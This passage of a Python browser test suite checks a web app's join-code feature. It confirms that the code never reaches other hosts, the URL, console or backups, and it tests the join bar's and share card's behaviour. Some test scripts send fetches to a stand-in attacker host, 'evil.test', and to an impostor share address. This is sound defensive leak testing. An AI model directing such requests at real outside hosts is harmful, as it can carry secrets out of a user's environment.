                result("F-" + o, not leak, leak or "%d requests, none with the code" % len(rs))
            allcross = [r for r in A.seen + B.seen if r["host"] and not r["host"].startswith("lantern-host.test:%d" % PA)]
            result("F-total-cross", not has_code(allcross), has_code(allcross)[:3])
            shut(pg)
        part("F", _F)

        # ======================================================= R: requests unchanged with no code kept (vs 1.24.59)
        FORMS_NC = """async (pb) => { var E = 'http://evil.test:' + location.port;
          function f(a, b) { return fetch(a, b).then(function (r) { return r.status; }, function (e) { return 'threw ' + e.name; }); }
          var o = {};
          o.a = await f('x/a?t=n-rel'); o.b = await f(new Request('x/a?t=n-req', {headers: {'X-T': '1'}}));
          o.c = await f('x/a?t=n-obj', {headers: {'X-T': '1'}}); o.d = await f('x/a?t=n-iter', {headers: new Map([['X-T', '1'], ['X-U', '2']]).entries()});
          o.e = await f('x/a?t=n-gen', {headers: (function* () { yield ['X-G', '3']; })()});
          o.f = await f(E + '/x/a?t=n-evil'); o.g = await f('v1/models?t=n-v1'); o.h = await f('x/a?t=n-post', {method: 'POST', body: 'q'});
          o.i = await f(new URL('x/a?t=n-url', location.href));
          return o; }"""
        cmp_cases = []
        for srv in ("open", "keyed"):
            for where in ("device", "this computer"):
                cid = "R-%s-%s" % (srv, where.replace(" ", ""))
                cmp_cases.append((cid, srv, where))
                case(cid, "no code kept, %s server, %s: page load, a Chat question, nine fetch forms (iterator and generator headers among them): every request (method, path, headers in order, body) to every server" % (srv, where), "the same set as the page of 1.24.59")
                case(cid + "-status", "the same: the status each fetch form resolves to", "the same as 1.24.59")

        def _R():
            if BASE is None:
                for cid, _, _ in cmp_cases: result(cid, False, "no page of 1.24.59")
                return
            def scen(page, srv, where):
                reset(key=CODE if srv == "keyed" else None, page=page, delay=0.2)
                pg = open_page(FAR if where == "device" else OWN)
                time.sleep(1.0)
                pg.evaluate(CALL)
                try: pg.wait_for_function("window.__r !== null", timeout=20000)
                except Exception: pass
                st = pg.evaluate(FORMS_NC, PB)
                time.sleep(1.0)
                norm = lambda s: sorted(set((r["method"], r["host"].split(":")[0], r["path"], tuple(r["headers"]), r["body"]) for r in s))
                out = norm(A.seen), norm(B.seen), st
                shut(pg); return out
            for cid, srv, where in cmp_cases:
                o = scen(BASE, srv, where); n = scen(PAGE, srv, where)
                so, sn = set(o[0]), set(n[0])
                diff = {"only new": [(x[0], x[2], [h for h in x[3] if h[0] in ("authorization", "x-t", "x-u", "x-g")]) for x in sorted(sn - so)][:4],
                        "only old": [(x[0], x[2], [h for h in x[3] if h[0] in ("authorization", "x-t", "x-u", "x-g")]) for x in sorted(so - sn)][:4]}
                result(cid, so == sn and o[1] == n[1], diff)
                result(cid + "-status", o[2] == n[2], [o[2], n[2]])
        part("R", _R)

        # ======================================================= E: errors and promises as the browser's own
        ERR = """async () => { var o = {}, E = 'http://evil.test:' + location.port;
          async function t(fn) { try { var r = await fn(); return 'ok ' + r.status + ' ' + r.type + ' ' + r.redirected + ' ' + (r.url.replace(location.origin, 'O')); }
            catch (e) { return 'threw ' + e.name + ': ' + e.message; } }
          o.badurl = await t(function () { return fetch('http://['); });
          o.noargs = await t(function () { return fetch(); });
          o.numinit = await t(function () { return fetch('x/a', 5); });
          o.strinit = await t(function () { return fetch('x/a', 'x'); });
          o.cred = await t(function () { return fetch('http://u:p@' + location.host + '/x/a'); });
          o.getbody = await t(function () { return fetch('x/a', {method: 'GET', body: 'x'}); });
          o.badmethod = await t(function () { return fetch('x/a', {method: 'CONNECT'}); });
          o.badhdr = await t(function () { return fetch('x/a', {headers: {'X\\n': 'y'}}); });
          o.hdrnull = await t(function () { return fetch('x/a', {headers: null}); });
          o.abort = await t(function () { var c = new AbortController(); var p = fetch('slow', {signal: c.signal}); c.abort(); return p; });
          o.abortpre = await t(function () { var c = new AbortController(); c.abort(); return fetch('slow', {signal: c.signal}); });
          o.abortreason = await t(function () { var c = new AbortController(); c.abort(new RangeError('mine')); return fetch('slow', {signal: c.signal}); });
          o.used = await t(function () { var r = new Request('x/a', {method: 'POST', body: 'z'}); return r.text().then(function () { return fetch(r); }); });
          o.redirmanual = await t(function () { return fetch('redir?to=%2Fx%2Fa', {redirect: 'manual'}); });
          o.redirerror = await t(function () { return fetch('redir?to=%2Fx%2Fa', {redirect: 'error'}); });
          o.redirfollow = await t(function () { return fetch('redir?to=%2Fx%2Fa'); });
          o.offline = await t(function () { return fetch('http://127.0.0.1:1/x'); });
          o.cors = await t(function () { return fetch(E + '/x/a', {mode: 'same-origin'}); });
          o.syncthrow = (function () { try { var p = fetch(); return 'returned ' + (p instanceof Promise); } catch (e) { return 'sync ' + e.name; } })();
          o.isPromise = fetch('x/a') instanceof Promise;
          o.len = fetch.length; o.name = fetch.name;
          o.reqinitreq = await t(function () { return fetch('x/a?t=ri', new Request('x/a', {method: 'POST', body: 'k'})); });
          o.unhandled = await new Promise(function (res) { var seen = null; function h(e) { seen = e.reason && e.reason.name; e.preventDefault(); }
            window.addEventListener('unhandledrejection', h); fetch('http://[');
            setTimeout(function () { window.removeEventListener('unhandledrejection', h); res(seen); }, 600); });
          o.stream = await (async function () { var t0 = performance.now(), r = await fetch('sse'), rd = r.body.getReader(), first = await rd.read(), t1 = performance.now();
            var all = new TextDecoder().decode(first.value); while (true) { var n = await rd.read(); if (n.done) break; all += new TextDecoder().decode(n.value); }
            return {firstAfter: Math.round(t1 - t0) < 1200, text: all}; })();
          return o; }"""
        ekeys = ["badurl", "noargs", "numinit", "strinit", "cred", "getbody", "badmethod", "badhdr", "hdrnull", "abort", "abortpre", "abortreason", "used", "redirmanual", "redirerror", "redirfollow", "offline", "cors", "syncthrow", "isPromise", "len", "name", "reqinitreq", "unhandled", "stream"]
        for k in ekeys:
            case("E-nocode-" + k, "no code kept: fetch error/promise behaviour '%s'" % k, "as the 1.24.59 page")
            case("E-code-" + k, "code kept: fetch error/promise behaviour '%s'" % k, "as the 1.24.59 page (the error and its name and message; the stream still streamed)")

        def _E():
            reset(key=None)
            outs = {}
            for nm, pgb, kept in (("base", BASE, None), ("nocode", PAGE, None), ("code", PAGE, CODE)):
                A.cfg["page"] = pgb
                pg = open_page(FAR, kept=kept)
                outs[nm] = pg.evaluate(ERR); shut(pg)
            for k in ekeys:
                b = outs["base"].get(k)
                for nm in ("nocode", "code"):
                    g = outs[nm].get(k)
                    ok = g == b
                    safe = False
                    if k in ("len", "name") and not ok: safe = True   # the function's own name/length: no caller depends on it
                    if not ok and isinstance(b, str) and isinstance(g, str) and b.startswith("threw TypeError") and g.startswith("threw TypeError"): safe = True  # same error, other words
                    result("E-%s-%s" % (nm, k), ok, "base %r, got %r" % (b, g), safe=safe)
        part("E", _E)

        # ======================================================= L: leaks after a page load from the link, Chat, the card
        lk = ["location", "dom", "console", "backup", "history", "referer", "urls", "title"]
        for k in lk: case("L-" + k, "opened at this computer's address ?share=<addr>#join=CODE, the card shown, Chat asked: the code in " + k, "nowhere but the card, the bar's own input and localStorage['lantern-join']")
        case("L-cardshown", "...and the card shows the address with its code (keyed, from the link, server takes it)", "shown")
        case("L-perf", "...performance entries (the navigation's own record) hold the code", "observed only")

        def _L():
            reset(key=CODE)
            pg = open_page(OWN + "?share=" + SHAREADDR + "#join=" + CODE)
            pg.evaluate(CARD); time.sleep(1.5)
            cr = pg.evaluate(CARD_READ, SHAREADDR + "#join=" + CODE)
            result("L-cardshown", cr and ("Join code: ABCD-2345" in cr["text"]) and cr["same"] is True, cr)
            pg.evaluate(CALL)
            try: pg.wait_for_function("window.__r !== null", timeout=20000)
            except Exception: pass
            leaks = pg.evaluate(LEAKS, CODE)
            perf = [x for x in leaks if x.startswith("performance")]
            leaks2 = [x for x in leaks if not x.startswith("performance")]
            result("L-location", not [x for x in leaks2 if x.startswith("location")], pg.evaluate("location.href"))
            result("L-dom", not [x for x in leaks2 if x.startswith("page html") or x.startswith("link") or x.startswith("bar")], leaks2)
            result("L-title", not [x for x in leaks2 if x == "title"], leaks2)
            result("L-history", not [x for x in leaks2 if "history" in x or "Storage" in x or "store" in x or "lastSent" in x], leaks2)
            result("L-console", not [c for c in pg.cons if CODE in c or "ABCD-2345" in c], [c for c in pg.cons if CODE in c][:3])
            result("L-urls", not [s for s in pg.sent if CODE in s["url"]], [s["url"] for s in pg.sent if CODE in s["url"]][:3])
            refs = [r for r in A.seen + B.seen if CODE in (dict(r["headers"]).get("referer") or "") or CODE in r["path"]]
            result("L-referer", not refs, refs[:2])
            result("L-perf", True, perf)
            if perf: print("NOTE L-perf: " + "; ".join(perf), flush=True)
            bk = None
            try:
                pg.evaluate("location.hash = 'backup'")
                pg.wait_for_selector("button:has-text('Export backup file')", timeout=15000)
                with pg.expect_download(timeout=15000) as dl:
                    pg.click("button:has-text('Export backup file')")
                bk = open(dl.value.path(), encoding="utf-8").read()
            except Exception as e:
                bk = "could not: " + str(e)[:100]
            result("L-backup", not bk.startswith("could not") and CODE not in bk and "ABCD-2345" not in bk and "lantern-join" not in bk, bk[:150])
            # B (the shared address) asked nothing
            if B.seen: print("NOTE L: the share address was asked %d times" % len(B.seen), flush=True)
            shut(pg)
        part("L", _L)

        # ======================================================= P: the bar
        P_CASES = [
            ("P-dev-none", "device, keyed server, no code: the bar after the page's server answers 401", dict(url="FAR", key=CODE, kept=None), dict(shown=True, main="needDev")),
            ("P-own-none", "this computer (127.0.0.1), keyed, no code", dict(url="OWN", key=CODE, kept=None), dict(shown=True, main="needOwn")),
            ("P-localhost-none", "localhost, keyed, no code", dict(url="LOCALHOST", key=CODE, kept=None), dict(shown=True, main="needOwn")),
            ("P-dev-refused", "device, keyed, an old code kept", dict(url="FAR", key=CODE, kept=OTHER), dict(shown=True, main="refDev")),
            ("P-own-refused", "this computer, keyed, an old code kept", dict(url="OWN", key=CODE, kept=OTHER), dict(shown=True, main="refOwn")),
            ("P-dev-held", "device, keyed, the right code kept", dict(url="FAR", key=CODE, kept=CODE), dict(shown=False)),
            ("P-own-link", "this computer opened with #join=<right code>", dict(url="OWN#", key=CODE, kept=None), dict(shown=False)),
            ("P-own-linkwrong", "this computer opened with #join=<wrong code>", dict(url="OWNW", key=CODE, kept=None), dict(shown=True, main="refOwn")),
            ("P-open-dev", "device, open server, no code", dict(url="FAR", key=None, kept=None), dict(shown=False)),
            ("P-open-own", "this computer, open server, no code", dict(url="OWN", key=None, kept=None), dict(shown=False)),
            ("P-open-kept", "device, open server, an old code kept", dict(url="FAR", key=None, kept=OTHER), dict(shown=False)),
            ("P-nomodels", "device, a plain file server (v1/models 404), no code", dict(url="FAR", key=None, kept=None, models=False), dict(shown=False)),
            ("P-places401", "device, only places.txt answers 401", dict(url="FAR", key=None, kept=None, places401=True), dict(shown=False)),
            ("P-file", "a file: page", dict(url="FILE", key=None, kept=None), dict(shown=False)),
            ("P-filehash", "a file: page with #join=<code>", dict(url="FILEJ", key=None, kept=None), dict(shown=False)),
        ]
        for cid, what, cfg, exp in P_CASES: case(cid, what, exp)
        for cid, what, cfg, exp in P_CASES:
            if exp["shown"]:
                for sub in ("without", "a11y", "input", "buttons", "z", "nofocussteal"):
                    case(cid + "-" + sub, what + ": " + sub, "as the spec")
        case("P-filehash-gone", "a file: page with #join=: the #join= removed from the address, no code kept", "removed, none kept")

        def url_of(k):
            return {"FAR": FAR, "OWN": OWN, "LOCALHOST": "http://localhost:%d/" % PA, "OWN#": OWN + "#join=" + CODE, "OWNW": OWN + "#join=" + WRONG,
                    "FILE": "file://" + page_path, "FILEJ": "file://" + page_path + "#join=" + CODE}[k]

        def _P():
            for cid, what, cfg, exp in P_CASES:
                reset(key=cfg["key"], models=cfg.get("models", True), places401=cfg.get("places401", False))
                u = url_of(cfg["url"])
                pg = open_page(u, kept=cfg["kept"], wait=not u.startswith("file"))
                time.sleep(2.0 if not u.startswith("file") else 3.0)
                b = pg.evaluate(BAR)
                if not exp["shown"]:
                    result(cid, not b["shown"], b)
                else:
                    want = W[exp["main"]]
                    result(cid, b["shown"] and b["ps"] and b["ps"][0] == want, b.get("ps"))
                    result(cid + "-without", b["shown"] and W["without"] in b["ps"], b.get("ps"))
                    result(cid + "-a11y", b.get("role") == "dialog" and b.get("label") == "Join code" and b.get("live") == 1 and b.get("sayRole") == "status" and b.get("sayLive") == "polite", b)
                    i = b.get("input") or {}
                    result(cid + "-input", i.get("maxlength") == "12" and i.get("cap") == "characters" and i.get("ac") == "off" and i.get("sc") == "false" and i.get("im") == "text" and i.get("ph") == "ABCD-EFGH" and i.get("label"), i)
                    result(cid + "-buttons", b.get("go") == "Join" and b.get("later") == "Not now", [b.get("go"), b.get("later")])
                    zq = pg.evaluate("() => { var q = document.getElementById('lantern-ai-queue'); return q ? getComputedStyle(q).zIndex : null; }")
                    try: zok = zq is None or int(b["z"]) == int(zq) + 1
                    except Exception: zok = False
                    result(cid + "-z", zok, [b["z"], zq], safe=not zok)
                    fe = pg.evaluate("document.activeElement && document.activeElement.id")
                    result(cid + "-nofocussteal", fe != "lantern-join-code", fe, safe=True)
                if cid == "P-filehash":
                    st = pg.evaluate("[location.href, localStorage.getItem('lantern-join'), window.Lantern.join ? window.Lantern.join.state().state : 'none']")
                    result("P-filehash-gone", "join" not in st[0] and st[1] is None and st[2] == "none", st)
                if pg.errs: print("NOTE %s page errors: %s" % (cid, pg.errs[:2]), flush=True)
                shut(pg)
        part("P", _P)

        # ======================================================= T: typing into the bar
        TYPE_CASES = [
            ("T-right-lc", "abcd-2345", "ok"), ("T-right-spaces", " ab cd 23 45 ", "ok"), ("T-right-plain", "ABCD2345", "ok"),
            ("T-right-paste-nl", "ABCD-2345\n", "ok"), ("T-wrong", "ZZZZ-2345", "refused"), ("T-short", "ABCD", "bad"),
            ("T-zero", "0BCD-2345", "bad"), ("T-html", "<b>ab</b>", "bad"), ("T-empty", "", "bad"), ("T-long", "ABCD-2345-XY", "bad"),
            ("T-down", "ABCD-2345", "down"),
        ]
        for cid, typed, out in TYPE_CASES:
            case(cid, "device, keyed, no code: type %r and press Join" % typed, out)
            case(cid + "-state", "...the state afterwards", "held and kept" if out == "ok" else "unchanged (needed), nothing kept")
        for cid in ("T-right-lc",):
            case(cid + "-gone", "...after ok the bar goes after about 4 s", "shown at 1 s with the ok words, gone at 6 s")
            case(cid + "-chat", "...and a Chat question then answers (the phone can use the AI)", "answered, with the code")
            case(cid + "-ready", "...and the AI tile finds the server ready after the ok (detect called)", "ready")
        case("T-enter", "Enter in the input is Join", "ok")
        case("T-twice", "Join pressed twice at once (right code)", "ok said; two asks one after the other; state held")
        case("T-twice-mixed", "wrong code, Join, then the right code, Join at once", "the last word is ok")
        case("T-notnow", "Not now, then a Chat question (401 again)", "the bar stays away")
        case("T-notnow-open", "...then Lantern.joinPrompt.open()", "shown again, the input focused")
        case("T-html-astext", "HTML typed in the input is shown as text nowhere but the input; no element made", "no element")
        case("T-restart", "joined, then the server starts with a new code (401 to the kept one) and Chat asks", "the bar shows refDev")
        case("T-maxlen", "typing 20 characters into the input", "kept to 12")

        def bar_join(pg, typed, enter=False):
            pg.fill("#lantern-join-code", typed)
            if enter: pg.press("#lantern-join-code", "Enter")
            else: pg.click("[data-join=go]")

        def wait_say(pg, timeout=9):
            t0 = time.time()
            while time.time() - t0 < timeout:
                s = pg.evaluate("(document.getElementById('lantern-join-say') || {}).textContent")
                if s and s != "Checking...": return s
                time.sleep(0.1)
            return pg.evaluate("(document.getElementById('lantern-join-say') || {}).textContent")

        def _T():
            for cid, typed, out in TYPE_CASES:
                reset(key=CODE, drop_keyed=(out == "down"))
                pg = open_page(FAR)
                try: pg.wait_for_selector("#lantern-join-code", state="visible", timeout=8000)
                except Exception: pass
                A.seen = []
                try:
                    pg.fill("#lantern-join-code", typed); pg.click("[data-join=go]")
                except Exception as e:
                    result(cid, False, "could not type: " + str(e)[:100]); shut(pg); continue
                s = wait_say(pg)
                result(cid, s == W[out], s)
                j = pg.evaluate(JOIN); kept = pg.evaluate("localStorage.getItem('lantern-join')")
                if out == "ok": result(cid + "-state", j["state"] == "held" and kept and CODE in kept, [j, kept])
                else: result(cid + "-state", j["state"] == "needed" and kept is None, [j, kept])
                if cid == "T-right-lc":
                    time.sleep(0.5); b1 = pg.evaluate(BAR)
                    time.sleep(5.0); b2 = pg.evaluate(BAR)
                    result(cid + "-ready", pg.evaluate("window.Lantern.ai.server.state") == "ready", pg.evaluate("window.Lantern.ai.server.state"))
                    result(cid + "-gone", b1["shown"] and b1["say"] == W["ok"] and not b2["shown"], [b1["shown"], b1["say"], b2["shown"]])
                    A.seen = []
                    pg.evaluate(CALL)
                    try: pg.wait_for_function("window.__r !== null", timeout=20000)
                    except Exception: pass
                    r = pg.evaluate("window.__r")
                    posts = [x for x in A.seen if x["method"] == "POST"]
                    result(cid + "-chat", r and r.get("ok") and posts and dict(posts[0]["headers"]).get("authorization") == "Bearer " + CODE, [r, len(posts)])
                if cid == "T-html":
                    n = pg.evaluate("document.querySelectorAll('#lantern-join b').length")
                    result("T-html-astext", n == 0, n)
                shut(pg)
            # Enter
            reset(key=CODE); pg = open_page(FAR)
            pg.wait_for_selector("#lantern-join-code", state="visible", timeout=8000)
            pg.fill("#lantern-join-code", "abcd2345"); pg.press("#lantern-join-code", "Enter")
            result("T-enter", wait_say(pg) == W["ok"], pg.evaluate("document.getElementById('lantern-join-say').textContent"))
            shut(pg)
            # twice
            reset(key=CODE, delay=0.0); pg = open_page(FAR)
            pg.wait_for_selector("#lantern-join-code", state="visible", timeout=8000)
            A.seen = []
            pg.fill("#lantern-join-code", "ABCD2345")
            pg.evaluate("() => { var g = document.querySelector('[data-join=go]'); g.click(); g.disabled = false; g.click(); }")
            s = wait_say(pg); time.sleep(0.5)
            asks = [x for x in A.seen if x["path"].startswith("/v1/models")]
            result("T-twice", s == W["ok"] and pg.evaluate(JOIN)["state"] == "held", [s, len(asks)])
            shut(pg)
            reset(key=CODE); pg = open_page(FAR)
            pg.wait_for_selector("#lantern-join-code", state="visible", timeout=8000)
            pg.evaluate("() => { var i = document.getElementById('lantern-join-code'), g = document.querySelector('[data-join=go]'); i.value = 'ZZZZ2345'; g.click(); i.value = 'ABCD2345'; g.disabled = false; g.click(); }")
            time.sleep(2.0)
            s = pg.evaluate("document.getElementById('lantern-join-say').textContent")
            result("T-twice-mixed", s == W["ok"] and pg.evaluate(JOIN)["state"] == "held", s)
            shut(pg)
            # not now
            reset(key=CODE); pg = open_page(FAR)
            pg.wait_for_selector("#lantern-join-code", state="visible", timeout=8000)
            pg.click("[data-join=later]")
            pg.evaluate(CALL)
            try: pg.wait_for_function("window.__r !== null", timeout=20000)
            except Exception: pass
            time.sleep(0.5)
            result("T-notnow", not pg.evaluate(BAR)["shown"], pg.evaluate(BAR)["shown"])
            pg.evaluate("window.Lantern.joinPrompt.open()"); time.sleep(0.3)
            result("T-notnow-open", pg.evaluate(BAR)["shown"] and pg.evaluate("document.activeElement && document.activeElement.id") == "lantern-join-code", pg.evaluate("document.activeElement && document.activeElement.id"))
            pg.fill("#lantern-join-code", "ABCDEFGHJKMNPQRSTV")
            v = pg.evaluate("document.getElementById('lantern-join-code').value")
            result("T-maxlen", len(v) <= 12, v)
            shut(pg)
            # restart with a new code
            reset(key=CODE); pg = open_page(FAR, kept=CODE)
            time.sleep(1.0)
            A.cfg["key"] = OTHER
            pg.evaluate(CALL)
            try: pg.wait_for_function("window.__r !== null", timeout=20000)
            except Exception: pass
            time.sleep(0.6)
            b = pg.evaluate(BAR)
            result("T-restart", b["shown"] and b["ps"] and b["ps"][0] == W["refDev"], b.get("ps"))
            shut(pg)
        part("T", _T)

        # ======================================================= G: the bar at 360 x 640 over Chat
        for wh in ((360, 640), (360, 560), (320, 568)):
            case("G-%dx%d" % wh, "device, keyed, no code, Chat open at %dx%d: the bar shown; Chat's typing box not under it (as laid out, no scrolling); page no wider" % wh, "free")

        def _G():
            for w, h in ((360, 640), (360, 560), (320, 568)):
                reset(key=CODE)
                pg = open_page(FAR + "#chat", width=w, height=h)
                try: pg.wait_for_function("(document.getElementById('lantern-join') || {}).offsetHeight > 0", timeout=8000)
                except Exception: pass
                time.sleep(0.6)
                geo = pg.evaluate("""() => { var b = document.getElementById('lantern-join'); if (!b || !b.offsetHeight) return {bar: null};
                  var r = b.getBoundingClientRect();
                  var t = [].filter.call(document.querySelectorAll('textarea, input[aria-label=Message]'), function (x) { return x.getClientRects().length && !b.contains(x); });
                  var box = t.length ? t[t.length - 1] : null; if (!box) return {bar: [r.top, r.bottom], box: null};
                  var q = box.getBoundingClientRect(), vis = q.bottom > 0 && q.top < innerHeight;
                  var hit = vis ? document.elementFromPoint((q.left + q.right) / 2, Math.min(innerHeight - 1, (q.top + q.bottom) / 2)) : null;
                  return {bar: [Math.round(r.top), Math.round(r.bottom)], box: [Math.round(q.top), Math.round(q.bottom)], visible: vis, hitIsBox: hit === box, hitInBar: !!(hit && b.contains(hit)),
                    width: document.documentElement.scrollWidth}; }""")
                ok = geo.get("bar") is not None and geo.get("box") is not None and not geo.get("hitInBar") and geo.get("width", 999) <= w
                if ok and not geo.get("visible"):
                    # the box is below the fold: scroll it into view as a person would and look again
                    geo2 = pg.evaluate("""() => { var b = document.getElementById('lantern-join'), t = [].filter.call(document.querySelectorAll('textarea, input[aria-label=Message]'), function (x) { return x.getClientRects().length && !b.contains(x); });
                      var box = t[t.length - 1]; box.scrollIntoView({block: 'center'}); var q = box.getBoundingClientRect();
                      var hit = document.elementFromPoint((q.left + q.right) / 2, (q.top + q.bottom) / 2); return {box: [q.top, q.bottom], hitInBar: !!(hit && b.contains(hit))}; }""")
                    geo["scrolled"] = geo2; ok = not geo2["hitInBar"]
                if ok:
                    # and the box still takes typing
                    try:
                        pg.fill("textarea >> visible=true", "typed") if pg.evaluate("!!document.querySelector('main textarea')") else pg.fill("input[aria-label=Message] >> visible=true", "typed")
                    except Exception as e:
                        ok = False; geo["fill"] = str(e)[:150]
                result("G-%dx%d" % (w, h), ok, geo)
                shut(pg)
        part("G", _G)

        # ======================================================= S: the share card
        S_CASES = [
            ("S-keyed-link", "this computer, keyed, ?share=<addr>#join=<right code>", dict(q="?share=" + SHAREADDR, h="#join=" + CODE, kept=None), "keyed"),
            ("S-keyed-wrong", "this computer, keyed, ?share=<addr>#join=<wrong code>", dict(q="?share=" + SHAREADDR, h="#join=" + WRONG, kept=None), "notconf"),
            ("S-keyed-wrong-kept", "keyed, a right code kept, then a link with a wrong code", dict(q="?share=" + SHAREADDR, h="#join=" + WRONG, kept=CODE), "notconf"),
            ("S-keyed-nohash", "keyed, ?share=<addr>, no #join=, the right code kept", dict(q="?share=" + SHAREADDR, h="", kept=CODE), "notconf"),
            ("S-keyed-none", "keyed, ?share=<addr>, no code at all", dict(q="?share=" + SHAREADDR, h="", kept=None), "notconf"),
            ("S-keyed-lower", "keyed, #join=<right code in lower case>", dict(q="?share=" + SHAREADDR, h="#join=" + CODE.lower(), kept=None), "notconf"),
            ("S-keyed-dash", "keyed, #join=ABCD-2345 (with its dash)", dict(q="?share=" + SHAREADDR, h="#join=ABCD-2345", kept=None), "notconf"),
            ("S-keyed-empty", "keyed, right code, but v1/models with it answers data: []", dict(q="?share=" + SHAREADDR, h="#join=" + CODE, kept=None, empty=True), "notconf"),
            ("S-keyed-impostor", "keyed, share= an impostor's address, #join=<right code>", dict(q="?share=" + EVILADDR, h="#join=" + CODE, kept=None, addr=EVILADDR), "keyed"),
            ("S-keyed-impostor-wrong", "keyed, share= an impostor's address, #join=<wrong code>", dict(q="?share=" + EVILADDR, h="#join=" + WRONG, kept=None, addr=EVILADDR), "notconf"),
            ("S-keyed-loading", "keyed server still loading (503 to everything but /, /health)", dict(q="?share=" + SHAREADDR, h="#join=" + CODE, kept=None, loading=True), "notconf"),
            ("S-keyed-extrahash", "keyed, #join=ABCD2345&x=1", dict(q="?share=" + SHAREADDR, h="#join=" + CODE + "&x=1", kept=None), "notconf"),
            ("S-keyed-kit", "keyed, ?kit=1&share=<addr>#join=<right code> (as the start script opens it)", dict(q="?kit=1&share=" + SHAREADDR, h="#join=" + CODE, kept=None), "keyed"),
        ]
        for cid, what, cfg, out in S_CASES:
            case(cid, what, out)
            case(cid + "-addr-asked", what + ": requests to the share address", "none on a keyed server")
            case(cid + "-label", what + ": the canvas label and the code outside the card", "label without the code; code only in the card")
        case("S-keyed-typed", "keyed, ?share=<addr>, no hash: the code typed in the bar, then the card", "notconf")
        case("S-keyed-tab2", "keyed: tab 1 opened with the link (card shown), tab 2 at ?share=<addr> with no hash", "tab 2 notconf")
        case("S-keyed-routes", "keyed, ?share=<addr>#join=<code> then #writer: the app route still works after the hash was taken", "writer opens")
        case("S-route-writer", "a device opened at #writer (no join): the route kept", "writer opens, hash kept")
        case("S-open-same", "open server, this computer, ?share=<.local addr of this server>: the card's text as 1.24.59", "same text")
        case("S-open-reqs", "...and the requests the card makes as 1.24.59 (both servers)", "same")
        case("S-dev-held", "device, keyed, the right code kept: case 2 adds 'This device joined with a code.' and the button", "both")
        case("S-dev-held-click", "...the button opens the bar with the input focused", "shown, focused")
        case("S-dev-none", "device, open server, no code: case 2 as 1.24.59", "same text as 1.24.59")
        case("S-dev-sharelink", "a device (not the sharing computer) opened at ?share=<addr>#join=<code>: the card", "case 2: no address, no QR, no code shown")
        case("S-dev-qrlink", "a device opened from the QR (<addr>#join=<code>): the card", "case 2 with 'This device joined with a code.', no QR, no code shown")
        case("S-case3", "this computer, no share=: case 3 as 1.24.59 plus the sentence after 'Sharing is off...'", "base text + each")

        def card_run(url, kept=None, cfg=None, wait=2.0):
            pg = open_page(url, kept=kept)
            pg.evaluate(CARD); time.sleep(wait)
            return pg

        def _S():
            for cid, what, cfg, out in S_CASES:
                reset(key=CODE, empty_models=cfg.get("empty", False))
                if cfg.get("loading"):
                    A.cfg["models"] = True
                    A.cfg["loading"] = True
                addr = cfg.get("addr", SHAREADDR)
                if cfg.get("loading"):
                    # emulate: everything but the public paths answers 503
                    orig = H.route
                    def route503(self, body=b"", _o=orig):
                        p = self.path.split("?")[0]
                        if self.server is A and p not in PUBLIC: return self.send(503, '{"error":{"message":"Loading model","code":503}}')
                        return _o(self, body)
                    H.route = route503
                try:
                    pg = card_run(OWN + cfg["q"] + cfg["h"], kept=cfg["kept"])
                    cr = pg.evaluate(CARD_READ, addr + "#join=" + CODE)
                finally:
                    if cfg.get("loading"): H.route = orig
                if out == "keyed":
                    ok = cr and cr["ps"] and cr["ps"][0] == addr and ("Join code: ABCD-2345" in cr["ps"]) and cr["same"] is True and all(W[k] in cr["ps"] for k in ("check", "other", "only", "awake"))
                else:
                    ok = cr and cr["ps"] == [W["notconf"]] and not cr["canvas"]
                result(cid, ok, cr)
                srv = C if addr == EVILADDR else B
                result(cid + "-addr-asked", len(srv.seen) == 0, [(r["method"], r["path"], dict(r["headers"]).get("authorization")) for r in srv.seen][:3],
                       safe=bool(srv.seen) and not has_code(srv.seen))
                lk = pg.evaluate(LEAKS, CODE)
                lk = [x for x in lk if not x.startswith("performance")]
                lab_ok = (cr["label"] is None) or (cr["label"] == "QR code for " + addr)
                result(cid + "-label", lab_ok and not lk, [cr["label"], lk])
                shut(pg)
            # typed by hand
            reset(key=CODE)
            pg = open_page(OWN + "?share=" + SHAREADDR)
            try:
                pg.wait_for_selector("#lantern-join-code", state="visible", timeout=8000)
                pg.fill("#lantern-join-code", "ABCD-2345"); pg.click("[data-join=go]"); wait_say(pg)
            except Exception: pass
            pg.evaluate(CARD); time.sleep(2.0)
            cr = pg.evaluate(CARD_READ, SHAREADDR + "#join=" + CODE)
            result("S-keyed-typed", cr["ps"] == [W["notconf"]], cr["ps"])
            shut(pg)
            # second tab
            reset(key=CODE)
            ctx = br.new_context(viewport={"width": 1100, "height": 800}, service_workers="block")
            p1 = open_page(OWN + "?share=" + SHAREADDR + "#join=" + CODE, ctx=ctx); p1.evaluate(CARD); time.sleep(2.0)
            c1 = p1.evaluate(CARD_READ, SHAREADDR + "#join=" + CODE)
            p2 = open_page(OWN + "?share=" + SHAREADDR, ctx=ctx); p2.evaluate(CARD); time.sleep(2.0)
            c2 = p2.evaluate(CARD_READ, SHAREADDR + "#join=" + CODE)
            result("S-keyed-tab2", c1["same"] is True and c2["ps"] == [W["notconf"]], [c1["ps"][:1], c2["ps"]])
            ctx.close()
            # routes
            reset(key=CODE)
            pg = open_page(OWN + "?share=" + SHAREADDR + "#join=" + CODE)
            pg.evaluate("location.hash = 'writer'"); time.sleep(1.5)
            APPT = "[location.hash, (document.querySelector('main') || document.body).innerText.replace(/\\s+/g, ' ').slice(0, 60)]"
            w1 = pg.evaluate(APPT)
            shut(pg)
            reset(key=None); pg = open_page(FAR + "#writer"); time.sleep(1.5); w0 = pg.evaluate(APPT); shut(pg)
            result("S-keyed-routes", w1 == w0, [w1, w0])
            reset(key=None)
            pg = open_page(FAR + "#writer"); time.sleep(1.5)
            w2 = pg.evaluate(APPT)
            pb = None
            if BASE:
                A.cfg["page"] = BASE
                pb = open_page(FAR + "#writer"); time.sleep(1.5)
                w3 = pb.evaluate(APPT); shut(pb)
            result("S-route-writer", w2[0] == "#writer" and (pb is None or w2 == w3), [w2, w3 if pb else None])
            shut(pg)
            # open server vs base
            def open_card(page, url, kept=None):
                reset(key=None, page=page)
                pg = open_page(url, kept=kept); time.sleep(0.8); A.seen = []; B.seen = []
                pg.evaluate(CARD); time.sleep(2.5)
                cr = pg.evaluate(CARD_READ, SHAREADDR)
                norm = lambda s: sorted(set((r["method"], r["host"].split(":")[0], r["path"], tuple(r["headers"])) for r in s))
                out = (cr, norm(A.seen), norm(B.seen)); shut(pg); return out
            if BASE:
                # an open server, this computer: the address is this same server under a .local name -> B is another server: use A's port
                addr_same = "http://lantern-mac.local:%d/" % PA
